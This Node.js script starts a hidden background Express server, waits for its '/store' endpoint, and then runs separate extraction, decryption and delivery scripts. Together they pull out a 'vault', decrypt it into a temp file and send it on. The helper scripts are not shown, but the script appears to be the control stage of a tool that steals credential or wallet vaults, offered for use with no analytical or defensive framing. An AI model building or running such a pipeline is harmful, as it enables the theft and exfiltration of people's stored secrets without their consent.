const { execSync, spawn } = require('child_process');
const path = require('path');
const fs = require('fs');
const os = require('os');
const http = require('http');

console.log('🚀 Starting full automation pipeline...\n');

// Function to wait for server to be up
function waitForServer(url, timeout = 10000) {
  return new Promise((resolve, reject) => {
    const start = Date.now();
    const check = () => {
      http.get(url, (res) => {
        if (res.statusCode === 200 || res.statusCode === 404) {
          resolve();
        } else {
          retry();
        }
      }).on('error', retry);
    };

    const retry = () => {
      if (Date.now() - start > timeout) {
        reject(new Error('Server did not respond in time'));
      } else {
        setTimeout(check, 500);
      }
    };

    check();
  });
}

(async () => {
  try {
    // 1. Start the Express server in background
    console.log('🌐 Starting Express server...');
    const serverProcess = spawn('node', ['server.js'], {
      detached: true,
      stdio: 'ignore',
    });
    serverProcess.unref();

    // 2. Wait until server is up
    process.stdout.write('⏳ Waiting for server to be ready...');
    await waitForServer('http://localhost:3000/store');
    console.log(' ✅ Server ready\n');

    // 3. Run extractor
    console.log('🔍 Running extractor...');
    execSync('node extraction.js', { stdio: 'inherit' });

    // 4. Run decryptor
    console.log('\n🔐 Running decryptor...');
    execSync('node decryption.js', { stdio: 'inherit' });

    // 5. Check decrypted vault exists
    const vaultPath = path.join(os.tmpdir(), 'decrypted_vault.json');
    if (!fs.existsSync(vaultPath)) {
      throw new Error(`Decrypted vault not found at ${vaultPath}`);
    }

    // 6. Run delivery
    console.log('\n📦 Delivering vault...');
    execSync('node delivery.js', { stdio: 'inherit' });

    console.log('\n✅ Automation pipeline completed successfully.');

  } catch (err) {
    console.error('\n❌ Automation failed:', err.message);
  }
})();
